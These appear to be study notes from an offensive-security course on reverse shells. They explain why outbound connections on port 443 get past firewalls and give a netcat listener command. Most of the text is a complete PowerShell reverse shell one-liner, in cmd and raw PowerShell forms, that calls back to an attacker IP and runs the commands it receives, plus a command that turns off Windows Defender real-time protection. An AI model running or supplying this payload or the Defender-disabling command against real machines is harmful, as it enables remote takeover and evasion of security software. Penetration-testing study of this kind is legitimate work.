## Section 5: Reverse Shells (Super Easy Notes)

### 1. What is a Reverse Shell?
In a Reverse Shell, your Kali machine waits (listens), and the victim machine connects back to you.

* **Attacker (Kali)** = **Server** (starts a listener).
* **Target (Victim)** = **Client** (connects to the attacker).

---

### 2. Why is a Reverse Shell Better Than a Bind Shell?
* Firewalls block unknown connections coming inside the network (so Bind Shells usually fail).
* Firewalls normally allow connections going outside to the internet on common ports like `443` (HTTPS), `80` (HTTP), or `53` (DNS).
* When the victim connects out to our port `443`, the firewall treats it like normal web traffic.

---

### 3. Windows PowerShell Reverse Shell (Step-by-Step)
Windows does not have `nc.exe` installed by default, so we use PowerShell, which is already built into Windows.

#### Step 1: Start Listener on Attacker (Kali)
Run this on your Kali terminal to wait for the connection on port `443` (use `rlwrap` for arrow-key support):
```bash
sudo rlwrap nc -lvnp 443
```
*(Note: We use `sudo` because port `443` is below `1024`.)*

#### Step 2: Run Payload on Target (Windows)
Choose the command based on **which shell you are currently inside** on Windows (replace `<KALI_IP>` with your `tun0` IP):

* **Option A: If you are inside `cmd.exe` (`C:\...>`) or a Web/SQL RCE Shell**
  Use `powershell -nop -c "..."` so CMD launches PowerShell and runs the script inside the double quotes:
  ```cmd
  powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<KALI_IP>',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
  ```
  * `-nop`: Starts PowerShell fast without loading user profile settings.
  * `-c`: Runs the command inside the double quotes.
  * `TCPClient('<KALI_IP>',443)`: Connects back to your Kali IP on port `443`.

* **Option B: If you are ALREADY inside an active PowerShell window (`PS C:\...>`)**
  **Do NOT** put outer double quotes `"..."` around the command! If you paste it inside quotes in PowerShell, PowerShell treats it as plain text and wipes out variables like `$client` and `$stream`. Paste the raw code directly starting from `$client`:
  ```powershell
  $client = New-Object System.Net.Sockets.TCPClient('<KALI_IP>',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
  ```

---

### 4. Antivirus & Firewall Notes
* **Windows Defender Block:** Windows Antivirus usually detects and blocks this raw PowerShell command (`ScriptContainedMaliciousContent`).
* **Turn Off Defender (For Lab Practice Only — Admin PowerShell):**
  ```powershell
  Set-MpPreference -DisableRealtimeMonitoring $true
  ```
* **Smart Firewalls (DPI):** Advanced firewalls check inside network packets (Deep Packet Inspection) and can still spot and block unencrypted reverse shells even on port `443`.
